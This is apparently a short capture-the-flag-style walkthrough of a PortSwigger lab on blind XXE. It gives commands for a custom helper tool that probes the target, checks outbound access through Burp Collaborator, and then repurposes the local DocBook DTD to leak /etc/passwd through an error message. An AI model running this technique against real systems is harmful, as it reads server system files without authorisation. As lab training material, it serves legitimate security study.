# Exploiting XXE to retrieve data by repurposing a local DTD

https://portswigger.net/web-security/xxe/blind/lab-xxe-trigger-error-message-by-repurposing-local-dtd

## Exploit

1. `python -m lib.xxe.probe <lab-url>` — the response does not echo the file, so this is blind.
2. Copy a Burp Collaborator payload (Collaborator tab → "Copy to clipboard").
3. `python -m lib.xxe.probe <lab-url> --file http://<collaborator-domain>/` then "Poll now" — no hit confirms outbound is not allowed.
4. `python -m lib.xxe.error <lab-url> --local-dtd /usr/share/yelp/dtd/docbookx.dtd --entity ISOamso`
5. Read the `/etc/passwd` contents from the error message in the response.
